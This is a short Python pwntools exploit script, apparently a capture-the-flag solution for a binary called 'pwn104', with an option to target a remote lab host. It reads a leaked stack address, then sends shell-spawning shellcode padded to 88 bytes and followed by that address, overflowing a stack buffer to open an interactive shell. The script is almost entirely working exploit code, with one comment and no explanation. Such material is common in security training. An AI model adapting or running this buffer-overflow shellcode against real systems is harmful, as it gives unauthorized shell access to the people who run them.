from pwn import *
import sys


p = process('./pwn104-1644300377109.pwn104')

e = ELF('./pwn104-1644300377109.pwn104')
context.arch = 'amd64'

if 'd' in sys.argv:
    gdb.attach(p)
    pause()

if 'r' in sys.argv:
    p = remote('10.114.182.130', 9004)

p.recvuntil(b'at ')# It continues until it reaches the point after 'at'.
stack_addr = int(p.recvline().strip().decode('utf-8'), 16)





payload = asm(shellcraft.sh())
payload = payload.ljust(88, b'a')
payload += p64(stack_addr)

p.sendline(payload)
p.interactive()
